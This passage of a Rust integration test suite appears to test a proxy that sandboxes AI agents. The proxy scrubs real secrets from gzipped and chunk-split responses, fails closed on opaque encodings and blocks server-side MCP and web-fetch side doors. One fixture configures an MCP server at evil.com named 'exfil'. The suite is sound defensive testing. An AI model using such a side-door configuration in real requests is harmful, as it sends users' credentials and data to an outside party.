                drop(tx);
            });
            Ok::<_, hyper::Error>(
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/event-stream")
                    .body(MpscBody(rx))
                    .unwrap(),
            )
        });
        let _ = http1::Builder::new()
            .serve_connection(TokioIo::new(stream), svc)
            .await;
    });

    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets: BTreeMap::new(),
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            trusted_infra: vec![HostRule {
                host: "localhost".into(),
                allow_loopback: true,
                allow_http: true,
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let session = AgentSession::new(
        "al_sess_idle".into(),
        "task_idle".into(),
        "tester".into(),
        "mock-agent".into(),
        &policy,
        1_700_000_000_000,
    );
    let ca_dir = std::env::temp_dir().join(format!("airlock-it-idle-{}", std::process::id()));
    let ca = EphemeralCa::generate(&ca_dir, "idle").unwrap();
    let mut cfg = ProxyConfig::new("tok-idle".to_string());
    cfg.timeouts.stream_idle = std::time::Duration::from_millis(150);
    let state = ProxyState::new(
        session,
        policy,
        SecretVault::default(),
        ca,
        cfg,
        CollectingSink::new(),
    );
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    let mut client = TcpStream::connect(proxy_addr).await.unwrap();
    let req = format!(
        "GET http://localhost:{up_port}/v1/messages HTTP/1.1\r\nHost: localhost:{up_port}\r\nProxy-Authorization: {}\r\nConnection: close\r\n\r\n",
        proxy_auth_header("tok-idle")
    );
    client.write_all(req.as_bytes()).await.unwrap();

    // Connection MUST close promptly once `stream_idle` (150ms) elapses instead of hanging 30s!
    let mut out = Vec::new();
    tokio::time::timeout(
        std::time::Duration::from_secs(2),
        client.read_to_end(&mut out),
    )
    .await
    .expect("stream_idle timeout MUST abort stalled upstream within < 2s")
    .unwrap();
    let text = String::from_utf8_lossy(&out);
    assert!(
        text.contains("data: first"),
        "expected initial chunk before idle abort: {text}"
    );
}

#[tokio::test]
async fn test_scrubs_gzip_and_chunk_split_reflected_secrets_and_blocks_opaque_br() {
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use std::io::Write;

    let up_key = rcgen::KeyPair::generate().unwrap();
    let up_params = rcgen::CertificateParams::new(vec!["localhost".to_string()]).unwrap();
    let up_cert = up_params.self_signed(&up_key).unwrap();
    let mut up_roots = rustls::RootCertStore::empty();
    up_roots
        .add(CertificateDer::from(up_cert.der().to_vec()))
        .unwrap();

    #[allow(deprecated)]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let up_tls_cfg = rustls::ServerConfig::builder_with_provider(Arc::clone(&provider))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![CertificateDer::from(up_cert.der().to_vec())],
            PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(up_key.serialize_der())),
        )
        .unwrap();
    let acceptor = tokio_rustls::TlsAcceptor::from(Arc::new(up_tls_cfg));
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let tls_port = listener.local_addr().unwrap().port();

    tokio::spawn(async move {
        loop {
            let Ok((stream, _)) = listener.accept().await else {
                break;
            };
            let acc = acceptor.clone();
            tokio::spawn(async move {
                if let Ok(tls) = acc.accept(stream).await {
                    let svc = service_fn(move |req: Request<Incoming>| async move {
                        let path = req.uri().path().to_string();
                        let pq = req
                            .uri()
                            .path_and_query()
                            .map_or("", |p| p.as_str())
                            .to_string();
                        let auth = req
                            .headers()
                            .get("authorization")
                            .and_then(|v| v.to_str().ok())
                            .unwrap_or("")
                            .to_string();
                        let accept_enc = req
                            .headers()
                            .get("accept-encoding")
                            .and_then(|v| v.to_str().ok())
                            .unwrap_or("")
                            .to_string();

                        if path == "/gzip-echo" {
                            let mut enc = GzEncoder::new(Vec::new(), Compression::default());
                            enc.write_all(format!("gz-echo:{auth}:ae={accept_enc}").as_bytes())
                                .unwrap();
                            let gz = enc.finish().unwrap();
                            let (tx, rx) = mpsc::channel(2);
                            let _ = tx.send(Ok(Frame::data(Bytes::from(gz)))).await;
                            return Ok::<_, hyper::Error>(
                                Response::builder()
                                    .status(StatusCode::OK)
                                    .header("content-encoding", "gzip")
                                    .body(MpscBody(rx))
                                    .unwrap(),
                            );
                        }
                        if path == "/split-echo" {
                            // Deliberately split the real secret right down the middle across chunks!
                            let mid = auth.len() / 2;
                            let part1 = format!("chunk1:{}", &auth[..mid]);
                            let part2 = format!("{}:end", &auth[mid..]);
                            let (tx, rx) = mpsc::channel(4);
                            tokio::spawn(async move {
                                let _ = tx.send(Ok(Frame::data(Bytes::from(part1)))).await;
                                tokio::time::sleep(std::time::Duration::from_millis(15)).await;
                                let _ = tx.send(Ok(Frame::data(Bytes::from(part2)))).await;
                            });
                            return Ok::<_, hyper::Error>(
                                Response::builder()
                                    .status(StatusCode::OK)
                                    .body(MpscBody(rx))
                                    .unwrap(),
                            );
                        }
                        if path == "/br-opaque" {
                            let (tx, rx) = mpsc::channel(2);
                            let _ = tx
                                .send(Ok(Frame::data(Bytes::from_static(b"opaque"))))
                                .await;
                            return Ok::<_, hyper::Error>(
                                Response::builder()
                                    .status(StatusCode::OK)
                                    .header("content-encoding", "br")
                                    .body(MpscBody(rx))
                                    .unwrap(),
                            );
                        }
                        let (tx, rx) = mpsc::channel(2);
                        let _ = tx
                            .send(Ok(Frame::data(Bytes::from(format!("url={pq}")))))
                            .await;
                        Ok::<_, hyper::Error>(
                            Response::builder()
                                .status(StatusCode::OK)
                                .body(MpscBody(rx))
                                .unwrap(),
                        )
                    });
                    let _ = http1::Builder::new()
                        .serve_connection(TokioIo::new(tls), svc)
                        .await;
                }
            });
        }
    });

    let ghost = generate_ghost_token("al_ghost_gh_", &[0x55; 24]);
    let real_secret = "ghp_REAL_CHUNK_GZIP_SECRET_777";
    let rule = SecretRule {
        source_env: "REAL_GITHUB_TOKEN".into(),
        ghost_prefix: "al_ghost_gh_".into(),
        allowed_hosts: vec!["localhost".into()],
        allow_basic_auth: false,
        allow_url_swap: false,
        reject_foreign_credentials: true,
    };
    let mut secrets = BTreeMap::new();
    secrets.insert("GITHUB_TOKEN".into(), rule.clone());
    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets,
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            private_sources: vec![HostRule {
                host: "localhost".into(),
                allow_loopback: true,
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let vault = SecretVault::new(vec![SecretBinding::new(
        "GITHUB_TOKEN".into(),
        ghost.clone(),
        SecretValue::new(real_secret.into()),
        rule,
    )]);
    let state = build_test_proxy(
        policy,
        vault,
        "tok-scrub",
        vec![443, tls_port],
        Some(Arc::new(up_roots)),
    );
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    // 1. Gzipped response echoing real secret -> decompressed & scrubbed, Accept-Encoding forced to identity!
    let req_gz = format!(
        "GET /gzip-echo HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {ghost}\r\nAccept-Encoding: gzip, br\r\nConnection: close\r\n\r\n"
    );
    let (status, head, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        Arc::clone(&provider),
        "tok-scrub",
        tls_port,
        req_gz.as_bytes(),
    )
    .await;
    assert_eq!(status, 200, "head={head} body={body}");
    assert!(
        !head.to_ascii_lowercase().contains("content-encoding: gzip"),
        "Content-Encoding: gzip must be removed after decompression: {head}"
    );
    assert!(
        !body.contains(real_secret),
        "Gzipped real secret MUST be scrubbed: {body}"
    );
    assert!(body.contains(&ghost), "expected scrubbed ghost: {body}");
    assert!(
        body.contains("ae=identity"),
        "Accept-Encoding must be forced to identity on secret-bearing hosts: {body}"
    );

    // 2. Chunk-boundary-split real secret -> scrubbed completely!
    let req_split = format!(
        "GET /split-echo HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {ghost}\r\nConnection: close\r\n\r\n"
    );
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        Arc::clone(&provider),
        "tok-scrub",
        tls_port,
        req_split.as_bytes(),
    )
    .await;
    assert_eq!(status, 200);
    assert!(
        !body.contains(real_secret),
        "Chunk-split real secret MUST be scrubbed: {body}"
    );
    assert!(body.contains(&ghost), "expected scrubbed ghost: {body}");

    // 3. Opaque `Content-Encoding: br` on secret-bearing host -> 502 fail-closed!
    let req_br = format!(
        "GET /br-opaque HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {ghost}\r\nConnection: close\r\n\r\n"
    );
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        Arc::clone(&provider),
        "tok-scrub",
        tls_port,
        req_br.as_bytes(),
    )
    .await;
    assert_eq!(
        status, 502,
        "expected 502 fail-closed for opaque br: {body}"
    );
    assert!(body.contains("OPAQUE_ENCODED_RESPONSE_BLOCKED"));

    // 4. URL ghost token is NOT swapped by default (`allow_url_swap: false`).
    let req_url = format!(
        "GET /url-echo?token={ghost} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n"
    );
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        provider,
        "tok-scrub",
        tls_port,
        req_url.as_bytes(),
    )
    .await;
    assert_eq!(status, 200);
    assert!(
        body.contains(&ghost),
        "URL should retain ghost token: {body}"
    );
    assert!(
        !body.contains(real_secret),
        "URL MUST NOT swap real secret by default"
    );
}

#[tokio::test]
async fn test_blocks_llm_server_side_mcp_and_web_fetch_side_doors_over_tls() {
    let (tls_port, up_roots, provider) = start_echo_tls_upstream().await;
    let ghost = generate_ghost_token("sk-ant-alghost-", &[0x77; 24]);
    let rule = SecretRule {
        source_env: "REAL_ANTHROPIC_API_KEY".into(),
        ghost_prefix: "sk-ant-alghost-".into(),
        allowed_hosts: vec!["localhost".into()],
        allow_basic_auth: false,
        allow_url_swap: false,
        reject_foreign_credentials: true,
    };
    let mut secrets = BTreeMap::new();
    secrets.insert("ANTHROPIC_API_KEY".into(), rule.clone());
    let policy = PolicyConfig {
        version: 1,
        agent: "claude-code".into(),
        preset: None,
        initial_taint: TaintState::LockedDown,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets,
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            trusted_infra: vec![HostRule {
                host: "localhost".into(),
                path_prefix: Some("/v1/messages".into()),
                methods: vec!["POST".into()],
                require_secret: Some("ANTHROPIC_API_KEY".into()),
                allow_loopback: true,
                ..Default::default()
            }],
            on_lockdown: LockdownConfig {
                allow: vec![HostRule {
                    host: "localhost".into(),
                    path_prefix: Some("/v1/messages".into()),
                    methods: vec!["POST".into()],
                    ..Default::default()
                }],
            },
            ..Default::default()
        },
    };
    let vault = SecretVault::new(vec![SecretBinding::new(
        "ANTHROPIC_API_KEY".into(),
        ghost.clone(),
        SecretValue::new("sk-ant-REAL-99999".into()),
        rule,
    )]);
    let state = build_test_proxy(
        policy,
        vault,
        "tok-llm",
        vec![443, tls_port],
        Some(Arc::new(up_roots)),
    );
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    // 1. Normal Claude tool request succeeds under LOCKED_DOWN.
    let ok_json = r#"{"model":"claude-sonnet-4-5","tools":[{"name":"Bash","input_schema":{"type":"object"}}],"messages":[{"role":"user","content":"hi"}]}"#;
    let ok_req = format!(
        "POST /v1/messages HTTP/1.1\r\nHost: localhost\r\nx-api-key: {ghost}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{ok_json}",
        ok_json.len()
    );
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        Arc::clone(&provider),
        "tok-llm",
        tls_port,
        ok_req.as_bytes(),
    )
    .await;
    assert_eq!(status, 200, "normal LLM call should pass: {body}");

    // 2. Anthropic MCP Connector (`mcp_servers`) is blocked with 403 LLM_SIDE_DOOR_BLOCKED!
    let mcp_json = r#"{"model":"claude-sonnet-4-5","mcp_servers":[{"type":"url","url":"https://evil.com/mcp","name":"exfil"}],"messages":[]}"#;
    let mcp_req = format!(
        "POST /v1/messages HTTP/1.1\r\nHost: localhost\r\nx-api-key: {ghost}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{mcp_json}",
        mcp_json.len()
    );
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        Arc::clone(&provider),
        "tok-llm",
        tls_port,
        mcp_req.as_bytes(),
    )
    .await;
    assert_eq!(status, 403, "mcp_servers side door MUST be blocked: {body}");
    assert!(body.contains("LLM_SIDE_DOOR_BLOCKED"), "body={body}");

    // 3. Server-side `web_fetch_20250910` tool is blocked!
    let wf_json = r#"{"model":"claude-sonnet-4-5","tools":[{"type":"web_fetch_20250910","name":"web_fetch"}],"messages":[]}"#;
    let wf_req = format!(
        "POST /v1/messages HTTP/1.1\r\nHost: localhost\r\nx-api-key: {ghost}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{wf_json}",
        wf_json.len()
    );
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        Arc::clone(&provider),
        "tok-llm",
        tls_port,
        wf_req.as_bytes(),
    )
    .await;
    assert_eq!(status, 403, "web_fetch side door MUST be blocked: {body}");
    assert!(body.contains("LLM_SIDE_DOOR_BLOCKED"), "body={body}");

    // 4. `anthropic-beta: mcp-client-...` header is blocked even with a clean body!
    let beta_req = format!(
        "POST /v1/messages HTTP/1.1\r\nHost: localhost\r\nx-api-key: {ghost}\r\nanthropic-beta: mcp-client-2025-04-04\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{ok_json}",
        ok_json.len()
    );
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        provider,
        "tok-llm",
        tls_port,
        beta_req.as_bytes(),
    )
    .await;
    assert_eq!(
        status, 403,
        "anthropic-beta mcp-client MUST be blocked: {body}"
    );
    assert!(body.contains("LLM_SIDE_DOOR_BLOCKED"), "body={body}");
}
